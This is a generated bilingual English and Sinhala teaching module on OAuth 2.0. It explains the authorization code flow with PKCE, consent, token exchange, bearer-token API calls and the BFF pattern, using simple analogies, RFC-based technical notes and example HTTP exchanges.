# OAuth 2.0 module text (English and Sinhala)

- **Generated** by `npm run docs:module-text` from
  `src/content/modules/oauth-2/text/`. Edit the TypeScript files, not this document.
- **Beginner** is written as if for a five-year-old, with an everyday example.
  **Advanced** keeps the technical depth and adds a worked example.
- **Sinhala** uses a friendly spoken style; technical terms stay in English.
- The learning objectives and scene notes are in
  [oauth-2.md](oauth-2.md).

---

## Main path

## Why OAuth · ඇයි OAuth

### 1. Delegation, not passwords · Password නෙවෙයි, අවසරය භාර දෙන එක

**Watch:** The Price Tracker page asks the Orders API for your orders with nothing to prove it may: the API answers 401 (“401 · no token”). Then each part shows its role: the page (“client · wants orders:read”), Shop Accounts (“authorization server”) and the Orders API (“resource server · your orders”).

**බලන්න:** Price Tracker page එක කිසිම ඔප්පුවක් නැතුව ඔයාගේ orders Orders API එකෙන් ඉල්ලනවා: API එක 401 කියලා උත්තර දෙනවා (“401 · token එකක් නැහැ”). ඊට පස්සේ හැම කොටසක්ම ඒකේ role එක පෙන්නනවා: page එක (“client · orders:read ඕනේ”), Shop Accounts (“authorization server”) සහ Orders API එක (“resource server · ඔයාගේ orders”).

#### Beginner

**In simple words**

Price Tracker wants to look at your shop orders. It could ask for your shop password, but then it could do anything you can, like buy things or change your address. Instead, the shop gives Price Tracker a special pass that only lets it look at your orders, and you can take the pass back any time.

**Like in real life**

A valet key. It starts the car and opens the door, but not the boot or the glovebox, and it isn’t your house key.

**සරලව කිව්වොත්**

Price Tracker ට ඔයාගේ කඩේ orders බලන්න ඕනේ. ඒකට ඔයාගේ කඩේ password එක ඉල්ලන්න පුළුවන්, හැබැයි එතකොට ඒකට ඔයාට පුළුවන් ඕනම දෙයක් කරන්න පුළුවන්, බඩු ගන්න, ඔයාගේ address එක වෙනස් කරන්න වගේ. ඒ වෙනුවට, කඩේ Price Tracker ට ඔයාගේ orders බලන්න විතරක් ඉඩ දෙන විශේෂ pass එකක් දෙනවා, ඔයාට ඕනම වෙලාවක ඒ pass එක ආපහු ගන්න පුළුවන්.

**සැබෑ ජීවිතයෙන් උදාහරණයක්**

Valet key එකක් වගේ. ඒකෙන් car එක start කරලා දොර අරින්න පුළුවන්, හැබැයි boot එක නැත්නම් glovebox එක අරින්න බැහැ, ඒක ඔයාගේ ගෙදර යතුරත් නෙවෙයි.

#### Advanced

**How it works**

- **OAuth 2.0 is delegated authorization::** a client gets limited access to a protected resource on behalf of its owner, without the owner’s credentials. Sharing passwords gives full access that can’t be taken back, and trains users to type passwords into other sites.
- **The four roles (RFC 6749 §1.1)::** the resource owner (you), the client (Price Tracker), the authorization server (Shop Accounts: authenticates you, asks for consent, issues tokens) and the resource server (the Orders API: accepts access tokens).
- **Scope:** names what’s being asked for: orders:read, not orders:write. RFC 9700 §2.3: tokens SHOULD carry the least privilege needed.
- **OAuth is about access, not about who you are.:** Logging in with an identity on top of it is OpenID Connect (its own module).
- **Not every app needs it.:** RFC 10017 §7.1: a first-party app on one domain can often use a plain session cookie; OAuth was made for third-party and federated access.

**Example**

_A call with no token_

```http
GET /orders HTTP/1.1
Host: api.shop.example

HTTP/1.1 401 Unauthorized
WWW-Authenticate: Bearer
```

**මෙය වැඩ කරන හැටි**

- **OAuth 2.0 කියන්නේ delegated authorization::** client එකකට protected resource එකකට, ඒකේ අයිතිකාරයා වෙනුවෙන්, අයිතිකාරයාගේ credentials නැතුව, සීමිත access එකක් ලැබෙනවා. Passwords share කරන එකෙන් ආපහු ගන්න බැරි සම්පූර්ණ access එකක් ලැබෙනවා, users ලා වෙන sites වල passwords type කරන්නත් පුරුදු වෙනවා.
- **Roles හතර (RFC 6749 §1.1)::** resource owner (ඔයා), client (Price Tracker), authorization server (Shop Accounts: ඔයාව authenticate කරලා, consent අහලා, tokens දෙනවා) සහ resource server (Orders API: access tokens පිළිගන්නවා).
- **Scope:** එකෙන් ඉල්ලන දේට නමක් දෙනවා: orders:read, orders:write නෙවෙයි. RFC 9700 §2.3: tokens වල අවශ්‍ය අවමම privilege එක තියෙන්න ඕනේ (SHOULD).
- **OAuth කියන්නේ access ගැන, ඔයා කවුද කියන එක ගැන නෙවෙයි.:** ඒ උඩින් identity එකකින් login වෙන එක OpenID Connect (ඒකටම module එකක් තියෙනවා).
- **හැම app එකකටම ඒක ඕනේ නැහැ.:** RFC 10017 §7.1: එක domain එකක තියෙන first-party app එකකට බොහෝ විට සාමාන්‍ය session cookie එකක් ඇති; OAuth හැදුවේ third-party සහ federated access වලට.

**උදාහරණය**

_Token එකක් නැති call එකක්_

```http
GET /orders HTTP/1.1
Host: api.shop.example

HTTP/1.1 401 Unauthorized
WWW-Authenticate: Bearer
```

_Words to know:_ OAuth 2.0, Resource owner, Client, Authorization server, Resource server, Scope · _Message:_ 401: no token

---

## Authorization code with PKCE · PKCE එක්ක authorization code

### 2. Off to Shop Accounts · Shop Accounts ට යනවා

**Watch:** The page makes a secret code_verifier, keeps it, and hashes it into a code_challenge (“verifier kept · challenge sent”). It sends the tab to Shop Accounts’ /authorize. Shop Accounts finds the redirect_uri registered exactly (“redirect_uri exact match ✓”) and stores the challenge with the request (“code_challenge saved (S256)”).

**බලන්න:** Page එක රහස් code_verifier එකක් හදලා, ඒක තියාගෙන, ඒක hash කරලා code_challenge එකක් හදනවා (“verifier ළඟ · challenge ගියා”). ඒක tab එක Shop Accounts ගේ /authorize එකට යවනවා. Shop Accounts redirect_uri එක හරියටම register කරලා තියෙනවා කියලා දකිනවා (“redirect_uri හරියටම ✓”), challenge එක request එකත් එක්ක තියාගන්නවා (“code_challenge තියාගත්තා”).

#### Beginner

**In simple words**

Price Tracker sends you to the shop’s own front desk to ask for the pass. It writes down a secret word and keeps it, and gives the desk only a scrambled version of it. Later, only whoever knows the real secret word can collect the pass.

**Like in real life**

A cloakroom where you keep half of a torn ticket; only the matching half gets the coat back.

**සරලව කිව්වොත්**

Price Tracker pass එක ඉල්ලන්න ඔයාව කඩේම front desk එකට යවනවා. ඒක රහස් වචනයක් ලියලා තියාගෙන, desk එකට දෙන්නේ ඒකේ අවුල් කරපු version එකක් විතරයි. පස්සේ, ඇත්ත රහස් වචනය දන්න කෙනාට විතරයි pass එක ගන්න පුළුවන්.

**සැබෑ ජීවිතයෙන් උදාහරණයක්**

ඉරපු ticket එකකින් භාගයක් ඔයා තියාගන්න cloakroom එකක් වගේ; ගැළපෙන භාගයට විතරයි coat එක ආපහු ලැබෙන්නේ.

#### Advanced

**How it works**

- **The authorization request (RFC 6749 §4.1.1, RFC 7636 §4.3):** is a browser navigation, so you log in on Shop Accounts’ own page, never on Price Tracker’s. It carries response_type=code (a code, not a token), client_id, redirect_uri, scope, state (a one-time random value bound to this browser) and code_challenge with code_challenge_method=S256.
- **PKCE (RFC 7636)::** the client makes a random code_verifier of 43–128 characters (§4.1) and sends BASE64URL(SHA256(ASCII(code_verifier))) as the challenge (§4.2). RFC 9700 §2.1.1: public clients MUST use PKCE, and S256 is the only method that doesn’t expose the verifier; OAuth 2.1 removes plain.
- **Exact matching::** RFC 9700 §2.1: authorization servers MUST compare redirect URIs by exact string match (localhost ports for native apps aside). Wildcards and prefixes have leaked codes to attacker-controlled pages.

**Example**

_The authorization request, with real PKCE values_

```http
GET /authorize?response_type=code
    &client_id=price-tracker
    &redirect_uri=https%3A%2F%2Fpricetracker.example%2Fcallback
    &scope=orders%3Aread
    &state=wZwQ6UWeUwb38kbsA5g_AA
    &code_challenge=ZcSWdvQgvMFZIMChtZcIFsJQHBStVl3Dy3abep3R-ks
    &code_challenge_method=S256 HTTP/1.1
Host: accounts.shop.example
```

**මෙය වැඩ කරන හැටි**

- **Authorization request එක (RFC 6749 §4.1.1, RFC 7636 §4.3):** browser navigation එකක්, ඒ නිසා ඔයා login වෙන්නේ Shop Accounts ගේම page එකේ, කවදාවත් Price Tracker ගේ එකේ නෙවෙයි. ඒකේ response_type=code (token එකක් නෙවෙයි, code එකක්), client_id, redirect_uri, scope, state (මේ browser එකට බැඳුණු එක පාරක random value එකක්) සහ code_challenge_method=S256 එක්ක code_challenge එක තියෙනවා.
- **PKCE (RFC 7636)::** client එක අකුරු 43–128 ක random code_verifier එකක් හදලා (§4.1), challenge එක විදිහට BASE64URL(SHA256(ASCII(code_verifier))) යවනවා (§4.2). RFC 9700 §2.1.1: public clients PKCE පාවිච්චි කරන්නම ඕනේ (MUST), verifier එක එළිදරව් නොකරන එකම method එක S256; OAuth 2.1 plain අයින් කරනවා.
- **හරියටම ගැළපීම::** RFC 9700 §2.1: authorization servers redirect URIs සසඳන්න ඕනේ හරියටම string match එකකින් (MUST) (native apps වල localhost ports හැර). Wildcards සහ prefixes නිසා attacker ගේ pages වලට codes leak වෙලා තියෙනවා.

**උදාහරණය**

_ඇත්ත PKCE values එක්ක authorization request එක_

```http
GET /authorize?response_type=code
    &client_id=price-tracker
    &redirect_uri=https%3A%2F%2Fpricetracker.example%2Fcallback
    &scope=orders%3Aread
    &state=wZwQ6UWeUwb38kbsA5g_AA
    &code_challenge=ZcSWdvQgvMFZIMChtZcIFsJQHBStVl3Dy3abep3R-ks
    &code_challenge_method=S256 HTTP/1.1
Host: accounts.shop.example
```

_Words to know:_ Authorization code flow, PKCE, Code verifier, Code challenge, Redirect URI, State · _Message:_ GET /authorize, with the code_challenge

---

### 3. Log in and say yes · Login වෙලා ඔව් කියනවා

**Watch:** Shop Accounts sends its login page. You log in and see “Price Tracker wants to: read your orders”. You allow it (“login ✓ · allow orders:read”).

**බලන්න:** Shop Accounts ඒකේ login page එක යවනවා. ඔයා login වෙලා “Price Tracker ට ඕනේ: ඔයාගේ orders කියවන්න” කියලා දකිනවා. ඔයා ඉඩ දෙනවා (“login ✓ · orders:read ට ඉඩ”).

#### Beginner

**In simple words**

At the shop’s front desk, you show who you are. The desk asks: “Price Tracker wants to look at your orders. Is that OK?” You say yes. Price Tracker never saw your password.

**Like in real life**

The bank asks you, not the shop, before it lets the shop take money.

**සරලව කිව්වොත්**

කඩේ front desk එකේදී ඔයා කවුද කියලා පෙන්නනවා. Desk එක අහනවා: “Price Tracker ට ඔයාගේ orders බලන්න ඕනේ. කමක් නැද්ද?” ඔයා ඔව් කියනවා. Price Tracker ඔයාගේ password එක දැක්කේම නැහැ.

**සැබෑ ජීවිතයෙන් උදාහරණයක්**

කඩේට සල්ලි ගන්න ඉඩ දෙන්න කලින් bank එක අහන්නේ ඔයාගෙන්, කඩෙන් නෙවෙයි.

#### Advanced

**How it works**

- **Authentication happens only at the authorization server.:** How (password, passkey, multi-factor) is Shop Accounts’ business; the client never sees credentials. That’s why the password grant is gone (step 8).
- **Consent:** shows the client’s name and the requested scopes. The server may grant fewer scopes than asked; the token response then lists the granted scope (RFC 6749 §5.1).
- **Remembered consent::** many servers skip the screen next time for the same client and scopes, so the flow can finish in one quick redirect.

**Example**

_The consent screen_

```
Price Tracker (pricetracker.example) wants to:
  ✓ Read your order history          orders:read
[ Deny ]  [ Allow ]
```

**මෙය වැඩ කරන හැටි**

- **Authentication වෙන්නේ authorization server එකේ විතරයි.:** කොහොමද (password, passkey, multi-factor) කියන එක Shop Accounts ගේ වැඩක්; client එක කවදාවත් credentials දකින්නේ නැහැ. Password grant එක නැති වුණේ ඒකයි (පියවර 8).
- **Consent:** එකේ client එකේ නමයි ඉල්ලපු scopes ටයි පෙන්නනවා. Server එකට ඉල්ලපු ඒවට වඩා අඩු scopes දෙන්න පුළුවන්; එතකොට token response එකේ දීපු scope එක තියෙනවා (RFC 6749 §5.1).
- **මතක තියාගත්තු consent::** ගොඩක් servers එකම client එකටයි scopes වලටයි ඊළඟ පාර screen එක skip කරනවා, ඒ නිසා flow එක එක ඉක්මන් redirect එකකින් ඉවර වෙන්න පුළුවන්.

**උදාහරණය**

_Consent screen එක_

```
Price Tracker (pricetracker.example) wants to:
  ✓ Read your order history          orders:read
[ Deny ]  [ Allow ]
```

_Words to know:_ Consent · _Message:_ The login and consent page

---

### 4. The code comes back · Code එක ආපහු එනවා

**Watch:** Shop Accounts redirects the tab to the registered redirect_uri with a code and the same state. The page compares state with the one it saved (“state matches ✓”) and holds the code (“code · one use, short-lived”).

**බලන්න:** Shop Accounts tab එක code එකක් සහ එකම state එක එක්ක register කරපු redirect_uri එකට redirect කරනවා. Page එක state එක තමන් තියාගත්තු එකත් එක්ක සසඳනවා (“state ගැළපෙනවා ✓”), code එක තියාගන්නවා (“code · එක පාරයි, කෙටි කාලයයි”).

#### Beginner

**In simple words**

The desk sends you back to Price Tracker with a small claim ticket. Price Tracker first checks the ticket comes from the visit it started, not from someone else. The ticket alone isn’t the pass yet, and it stops working very soon.

**Like in real life**

A coat-check ticket that’s only good tonight, and only with your half.

**සරලව කිව්වොත්**

Desk එක පොඩි claim ticket එකක් එක්ක ඔයාව ආපහු Price Tracker ට යවනවා. Price Tracker මුලින්ම ticket එක ආවේ තමන් පටන් ගත්තු visit එකෙන්ද, වෙන කෙනෙක්ගෙන් නෙවෙයිද කියලා check කරනවා. Ticket එක විතරක් තාම pass එක නෙවෙයි, ඒක ඉක්මනටම වැඩ නොකර නවතිනවා.

**සැබෑ ජීවිතයෙන් උදාහරණයක්**

අද රෑට විතරක්, ඔයාගේ භාගයත් එක්ක විතරක් වලංගු coat-check ticket එකක් වගේ.

#### Advanced

**How it works**

- **The authorization response (RFC 6749 §4.1.2):** goes to the exact redirect_uri, with code and the unchanged state.
- **The code is short-lived and single-use::** it MUST expire shortly (a maximum of 10 minutes is RECOMMENDED) and the client MUST NOT use it twice.
- **CSRF::** clients MUST stop an attacker from feeding their own code into your session (RFC 9700 §2.1). A one-time state bound to the browser does it; PKCE does it too, if the client has made sure the server supports PKCE (§4.7.1). Keeping state is still common, and it can carry where to go back to in the app.
- **The code travels in a URL,:** which is why it’s useless on its own (scenario “A stolen authorization code”).

**Example**

_The redirect back_

```http
HTTP/1.1 302 Found
Location: https://pricetracker.example/callback?code=SplxlOBeZQQYbYS6WxSbIA&state=wZwQ6UWeUwb38kbsA5g_AA
```

**මෙය වැඩ කරන හැටි**

- **Authorization response එක (RFC 6749 §4.1.2):** code එකයි වෙනස් නොවුණ state එකයි එක්ක හරියටම redirect_uri එකට යනවා.
- **Code එක කෙටි කාලෙකට, එක පාරකට විතරයි::** ඒක ඉක්මනට expire වෙන්නම ඕනේ (MUST) (උපරිම විනාඩි 10 ක් RECOMMENDED), client එක ඒක දෙපාරක් පාවිච්චි කරන්න බැහැ (MUST NOT).
- **CSRF::** attacker කෙනෙක් තමන්ගේ code එක ඔයාගේ session එකට දාන එක clients නවත්තන්නම ඕනේ (MUST) (RFC 9700 §2.1). Browser එකට බැඳුණු එක පාරක state එකකින් ඒක වෙනවා; server එක PKCE support කරනවා කියලා client එක තහවුරු කරගෙන නම් PKCE එකෙනුත් ඒක වෙනවා (§4.7.1). state තියාගන්න එක තාමත් සාමාන්‍යයි, app එකේ ආපහු යන්න ඕනේ තැනත් ඒකේ යවන්න පුළුවන්.
- **Code එක යන්නේ URL එකක,:** ඒ නිසයි ඒක තනියම වැඩක් නැත්තේ (scenario “හොරකම් කරපු authorization code එකක්”).

**උදාහරණය**

_ආපහු redirect එක_

```http
HTTP/1.1 302 Found
Location: https://pricetracker.example/callback?code=SplxlOBeZQQYbYS6WxSbIA&state=wZwQ6UWeUwb38kbsA5g_AA
```

_Words to know:_ Authorization code, CSRF (in OAuth) · _Message:_ 302 back to /callback, with the code and state

---

### 5. Swap the code for tokens · Code එක tokens වලට මාරු කරනවා

**Watch:** The page sends POST /token with the code and its secret code_verifier. Shop Accounts hashes the verifier and compares it with the challenge from step 2 (“SHA-256(verifier) = challenge ✓”), then answers with tokens (“access 10 min · refresh 8 h”).

**බලන්න:** Page එක code එකයි ඒකේ රහස් code_verifier එකයි එක්ක POST /token යවනවා. Shop Accounts verifier එක hash කරලා පියවර 2 එකේ challenge එකත් එක්ක සසඳනවා (“SHA-256(verifier) = challenge ✓”), ඊට පස්සේ tokens එක්ක උත්තර දෙනවා (“access මි. 10 · refresh පැ. 8”).

#### Beginner

**In simple words**

Price Tracker goes back to the desk with the claim ticket and the secret word it kept. The desk scrambles the secret word the same way and checks it matches the scrambled one from before. It does, so Price Tracker gets the pass, plus a second ticket for getting a new pass later.

**Like in real life**

A parcel locker: the text message tells you which locker, but only the PIN opens it.

**සරලව කිව්වොත්**

Price Tracker claim ticket එකයි තියාගත්තු රහස් වචනයයි අරගෙන ආපහු desk එකට යනවා. Desk එක රහස් වචනය එකම විදිහට අවුල් කරලා, කලින් එකට ගැළපෙනවද බලනවා. ගැළපෙනවා, ඒ නිසා Price Tracker ට pass එක ලැබෙනවා, පස්සේ අලුත් pass එකක් ගන්න දෙවෙනි ticket එකකුත් එක්ක.

**සැබෑ ජීවිතයෙන් උදාහරණයක්**

Parcel locker එකක් වගේ: text message එකෙන් මොන locker එකද කියනවා, හැබැයි ඒක අරින්නේ PIN එකෙන් විතරයි.

#### Advanced

**How it works**

- **The token request (RFC 6749 §4.1.3, RFC 7636 §4.5):** is a back-channel POST with grant_type=authorization_code, the code, client_id, the redirect_uri (required in OAuth 2.0 if it was in the authorization request; OAuth 2.1 drops it, §10.2) and the code_verifier.
- **The server checks:** BASE64URL-ENCODE(SHA256(ASCII(code_verifier))) == code_challenge; if not, it MUST answer invalid_grant (RFC 7636 §4.6). It also MUST NOT accept a verifier for a code that had no challenge, so PKCE can’t be switched off (RFC 9700 §4.8).
- **A public client:** (code in a browser) can’t keep a secret, so it has no client authentication; PKCE is what ties the code to it. A confidential client (a server, like the BFF in step 7) also authenticates itself.
- **The response (RFC 6749 §5.1)::** access_token, token_type (Bearer), expires_in, and optionally refresh_token and scope. It’s sent with Cache-Control: no-store.

**Example**

_The token request and response_

```http
POST /token HTTP/1.1
Host: accounts.shop.example
Content-Type: application/x-www-form-urlencoded

grant_type=authorization_code&code=SplxlOBeZQQYbYS6WxSbIA
&client_id=price-tracker
&redirect_uri=https%3A%2F%2Fpricetracker.example%2Fcallback
&code_verifier=iyqwonIq4zyDwD1Oz9t11D1cZPHYkfoFJhW04-dXlCk

HTTP/1.1 200 OK
Content-Type: application/json
Cache-Control: no-store

{"access_token": "at_8Qm…", "token_type": "Bearer", "expires_in": 600,
 "refresh_token": "rt_1…", "scope": "orders:read"}
```

**මෙය වැඩ කරන හැටි**

- **Token request එක (RFC 6749 §4.1.3, RFC 7636 §4.5):** grant_type=authorization_code, code එක, client_id, redirect_uri (authorization request එකේ තිබ්බා නම් OAuth 2.0 වල ඕනේ; OAuth 2.1 ඒක අයින් කරනවා, §10.2) සහ code_verifier එක එක්ක back-channel POST එකක්.
- **Server එක check කරනවා:** BASE64URL-ENCODE(SHA256(ASCII(code_verifier))) == code_challenge; නැත්නම් ඒක invalid_grant කියලා උත්තර දෙන්නම ඕනේ (MUST) (RFC 7636 §4.6). Challenge එකක් නැති code එකකට verifier එකක් පිළිගන්නත් බැහැ (MUST NOT), ඒ නිසා PKCE off කරන්න බැහැ (RFC 9700 §4.8).
- **Public client එකකට:** (browser එකේ code) secret එකක් තියාගන්න බැහැ, ඒ නිසා ඒකට client authentication නැහැ; code එක ඒකට බඳින්නේ PKCE. Confidential client එකක් (පියවර 7 එකේ BFF එක වගේ server එකක්) තමන්වත් authenticate කරනවා.
- **Response එක (RFC 6749 §5.1)::** access_token, token_type (Bearer), expires_in, සහ ඕනේ නම් refresh_token සහ scope. ඒක Cache-Control: no-store එක්ක යවනවා.

**උදාහරණය**

_Token request එකයි response එකයි_

```http
POST /token HTTP/1.1
Host: accounts.shop.example
Content-Type: application/x-www-form-urlencoded

grant_type=authorization_code&code=SplxlOBeZQQYbYS6WxSbIA
&client_id=price-tracker
&redirect_uri=https%3A%2F%2Fpricetracker.example%2Fcallback
&code_verifier=iyqwonIq4zyDwD1Oz9t11D1cZPHYkfoFJhW04-dXlCk

HTTP/1.1 200 OK
Content-Type: application/json
Cache-Control: no-store

{"access_token": "at_8Qm…", "token_type": "Bearer", "expires_in": 600,
 "refresh_token": "rt_1…", "scope": "orders:read"}
```

_Words to know:_ Token endpoint, Access token, Refresh token, Public client, Confidential client · _Message:_ POST /token, with the code and code_verifier

---

### 6. Call the API with the token · Token එකෙන් API එකට call කරනවා

**Watch:** The page calls GET /orders with Authorization: Bearer at_8Qm…. The Orders API checks the token: not expired, meant for this API, with the scope orders:read (“orders:read · audience ✓”). It answers with your orders.

**බලන්න:** Page එක Authorization: Bearer at_8Qm… එක්ක GET /orders call කරනවා. Orders API එක token එක check කරනවා: expire වෙලා නැහැ, මේ API එකට හදපු එකක්, orders:read scope එක තියෙනවා (“orders:read · audience ✓”). ඒක ඔයාගේ orders එක්ක උත්තර දෙනවා.

#### Beginner

**In simple words**

Price Tracker shows the pass at the orders counter. The counter checks the pass is real, still valid, made for this counter, and allows looking at orders. It is, so Price Tracker gets your order list. It still can’t buy anything.

**Like in real life**

A wristband at a festival gets you into the area it’s for, and only until it expires.

**සරලව කිව්වොත්**

Price Tracker pass එක orders counter එකේ පෙන්නනවා. Counter එක pass එක ඇත්තද, තාම වලංගුද, මේ counter එකටම හදපු එකක්ද, orders බලන්න ඉඩ දෙනවද කියලා check කරනවා. ඔව්, ඒ නිසා Price Tracker ට ඔයාගේ order list එක ලැබෙනවා. ඒකට තාමත් මුකුත් ගන්න බැහැ.

**සැබෑ ජීවිතයෙන් උදාහරණයක්**

Festival එකක wristband එකකින් යන්න පුළුවන් ඒකට අදාළ area එකට විතරයි, ඒකත් expire වෙනකම් විතරයි.

#### Advanced

**How it works**

- **Bearer tokens:** go in the Authorization header (RFC 6750 §2.1). Whoever holds one can use it, so it must be kept secret. They SHOULD NOT go in page URLs (§5.3), and OAuth 2.1 drops the query-string option altogether.
- **The resource server MUST check:** that the token hasn’t expired and was issued with the right scope for this resource (OAuth 2.1 §5.2). It checks it either by asking the authorization server (introspection, RFC 7662) or by verifying a signed, self-contained token such as a JWT (RFC 9068; JWT internals are their own module).
- **Audience::** RFC 9700 §2.3: tokens SHOULD be restricted to one API, and the API MUST refuse tokens that weren’t meant for it, so a token leaked from another API can’t be replayed here.
- **Errors (RFC 6750 §3.1)::** invalid_token → 401 (expired, revoked, bad), and insufficient_scope → 403.
- **Sender-constrained tokens:** (DPoP, mutual TLS) bind a token to a key the client holds, so a stolen one is useless; RFC 9700 §2.2.1 says they SHOULD be used (their own topic).

**Example**

_The API call_

```http
GET /orders HTTP/1.1
Host: api.shop.example
Authorization: Bearer at_8Qm…

HTTP/1.1 200 OK
Content-Type: application/json

{"orders": [{"id": 1042, "item": "Kettle", "price": 4999}, …]}
```

**මෙය වැඩ කරන හැටි**

- **Bearer tokens:** යන්නේ Authorization header එකේ (RFC 6750 §2.1). ඒක අතේ තියෙන ඕනම කෙනෙක්ට ඒක පාවිච්චි කරන්න පුළුවන්, ඒ නිසා ඒක රහසිගතව තියාගන්න ඕනේ. ඒවා page URLs වල යවන්න හොඳ නැහැ (SHOULD NOT) (§5.3), OAuth 2.1 query-string option එකම අයින් කරනවා.
- **Resource server එක check කරන්නම ඕනේ (MUST):** token එක expire වෙලා නැද්ද, මේ resource එකට හරි scope එක එක්කද දුන්නේ කියලා (OAuth 2.1 §5.2). ඒක check කරන්නේ authorization server එකෙන් අහලා (introspection, RFC 7662), නැත්නම් JWT වගේ signed, self-contained token එකක් verify කරලා (RFC 9068; JWT ඇතුළත ඒකටම module එකක්).
- **Audience::** RFC 9700 §2.3: tokens එක API එකකට සීමා කරන්න ඕනේ (SHOULD), API එක තමන්ට හදපු නැති tokens ප්‍රතික්ෂේප කරන්නම ඕනේ (MUST), ඒ නිසා වෙන API එකකින් leak වුණ token එකක් මෙතන replay කරන්න බැහැ.
- **Errors (RFC 6750 §3.1)::** invalid_token → 401 (expire වෙලා, revoke කරලා, නරක), insufficient_scope → 403.
- **Sender-constrained tokens:** (DPoP, mutual TLS) token එකක් client ළඟ තියෙන key එකකට බඳිනවා, ඒ නිසා හොරකම් කරපු එකක් වැඩක් නැහැ; RFC 9700 §2.2.1 කියනවා ඒවා පාවිච්චි කරන්න ඕනේ කියලා (SHOULD) (ඒකටම topic එකක්).

**උදාහරණය**

_API call එක_

```http
GET /orders HTTP/1.1
Host: api.shop.example
Authorization: Bearer at_8Qm…

HTTP/1.1 200 OK
Content-Type: application/json

{"orders": [{"id": 1042, "item": "Kettle", "price": 4999}, …]}
```

_Words to know:_ Bearer token, Audience · _Message:_ GET /orders, with the Bearer token

---

## In the browser · Browser එක ඇතුළේ

### 7. Where the tokens live · Tokens තියෙන්නේ කොහෙද

**Watch:** Price Tracker adds a BFF on its own domain. The BFF runs the code flow as a confidential client: it swaps the code at Shop Accounts with its own client secret and PKCE, and keeps the tokens (“tokens kept here”). The page gets only a session cookie (“only an HttpOnly cookie”). When the page asks for orders, it calls the BFF with the cookie; the BFF adds the access token and forwards the call to the Orders API.

**බලන්න:** Price Tracker තමන්ගේම domain එකේ BFF එකක් එකතු කරනවා. BFF එක confidential client එකක් විදිහට code flow එක run කරනවා: ඒක තමන්ගේම client secret එකයි PKCE එකයි එක්ක Shop Accounts එකේ code එක මාරු කරලා, tokens තියාගන්නවා (“tokens මෙතන තියාගන්නවා”). Page එකට ලැබෙන්නේ session cookie එකක් විතරයි (“HttpOnly cookie එකක් විතරයි”). Page එකට orders ඕනේ වුණාම, ඒක cookie එකත් එක්ක BFF එකට call කරනවා; BFF එක access token එක දාලා call එක Orders API එකට forward කරනවා.

#### Beginner

**In simple words**

Instead of carrying the pass in its pocket, where a pickpocket could take it, Price Tracker leaves it with its own guard at home. The page only gets a wristband that the guard recognises. When the page wants your orders, it asks the guard, and the guard shows the pass.

**Like in real life**

A hotel keeps your passport in the safe and gives you a room card instead.

**සරලව කිව්වොත්**

Pickpocket කෙනෙක්ට ගන්න පුළුවන් සාක්කුවේ pass එක තියාගන්නේ නැතුව, Price Tracker ඒක ගෙදර තමන්ගේම මුරකාරයා ළඟ තියනවා. Page එකට ලැබෙන්නේ මුරකාරයා අඳුනගන්න wristband එකක් විතරයි. Page එකට ඔයාගේ orders ඕනේ වුණාම, ඒක මුරකාරයාගෙන් අහනවා, මුරකාරයා pass එක පෙන්නනවා.

**සැබෑ ජීවිතයෙන් උදාහරණයක්**

Hotel එකක් ඔයාගේ passport එක safe එකේ තියලා ඒ වෙනුවට room card එකක් දෙනවා වගේ.

#### Advanced

**How it works**

- **RFC 10017 §6 ranks three patterns, in decreasing order of security::** 1. Backend for Frontend (BFF): a backend is the confidential client, keeps the tokens and forwards every API call; the browser never sees a token. 2. Token-mediating backend: a backend gets the tokens but hands the access token to the browser, which calls APIs directly. 3. Browser-based client: everything happens in the browser (chapter 2).
- **The BFF’s cookie (§6.1.3.2)::** Secure and HttpOnly MUST be set; SameSite=Strict, Path=/ and a __Host-Http- name SHOULD be. HttpOnly means no script, including an injected one, can read it.
- **What it doesn’t stop::** injected script can still make requests through the page while it’s open, and the BFF will add the token to them (§5.1.4). It can’t take the tokens away and use them later from elsewhere.
- **Same name, different job::** the Backend for Frontend module’s BFF shapes data for one front end; this BFF exists to hold OAuth tokens. One backend can do both.
- **OpenID Connect:** fits on top: with scope=openid the BFF also gets an ID token telling it who logged in (§6.1.2.4; its own module). This step skips the redirects through the browser: they’re the same as chapter 2, now ending at the BFF.

**Example**

_The session cookie, then a call through the BFF_

```http
HTTP/1.1 302 Found
Location: /
Set-Cookie: __Host-Http-session=6f1c…; Secure; HttpOnly; SameSite=Strict; Path=/

GET /bff/orders HTTP/1.1
Host: pricetracker.example
Cookie: __Host-Http-session=6f1c…
```

**මෙය වැඩ කරන හැටි**

- **RFC 10017 §6 patterns තුනක් ආරක්ෂාව අඩු වෙන පිළිවෙළට පෙළගස්වනවා::** 1. Backend for Frontend (BFF): backend එකක් confidential client එක වෙලා, tokens තියාගෙන, හැම API call එකක්ම forward කරනවා; browser එක කවදාවත් token එකක් දකින්නේ නැහැ. 2. Token-mediating backend: backend එකක් tokens අරගෙන access token එක browser එකට දෙනවා, browser එක APIs වලට කෙලින්ම call කරනවා. 3. Browser-based client: හැමදේම වෙන්නේ browser එකේ (2 වෙනි පරිච්ඡේදය).
- **BFF එකේ cookie එක (§6.1.3.2)::** Secure සහ HttpOnly set කරන්නම ඕනේ (MUST); SameSite=Strict, Path=/ සහ __Host-Http- නමක් තියෙන්න ඕනේ (SHOULD). HttpOnly කියන්නේ inject කරපු එකක් ඇතුළුව කිසිම script එකකට ඒක කියවන්න බැහැ කියන එක.
- **ඒක නවත්තන්නේ නැති දේ::** page එක open කරලා තියෙද්දී inject කරපු script එකකට page එක හරහා requests යවන්න තාමත් පුළුවන්, BFF එක ඒවාටත් token එක දානවා (§5.1.4). ඒකට tokens අරගෙන ගිහින් පස්සේ වෙන තැනක ඉඳන් පාවිච්චි කරන්න බැහැ.
- **එකම නම, වෙනස් වැඩේ::** Backend for Frontend module එකේ BFF එක එක front end එකකට data හැඩගස්වනවා; මේ BFF එක තියෙන්නේ OAuth tokens තියාගන්න. එක backend එකකට දෙකම කරන්න පුළුවන්.
- **OpenID Connect:** මේ උඩින් ගැළපෙනවා: scope=openid එක්ක BFF එකට කවුද login වුණේ කියලා කියන ID token එකකුත් ලැබෙනවා (§6.1.2.4; ඒකටම module එකක්). මේ පියවර browser එක හරහා යන redirects පෙන්නන්නේ නැහැ: ඒවා 2 වෙනි පරිච්ඡේදයේ වගේමයි, දැන් ඉවර වෙන්නේ BFF එකේ.

**උදාහරණය**

_Session cookie එක, ඊට පස්සේ BFF එක හරහා call එකක්_

```http
HTTP/1.1 302 Found
Location: /
Set-Cookie: __Host-Http-session=6f1c…; Secure; HttpOnly; SameSite=Strict; Path=/

GET /bff/orders HTTP/1.1
Host: pricetracker.example
Cookie: __Host-Http-session=6f1c…
```

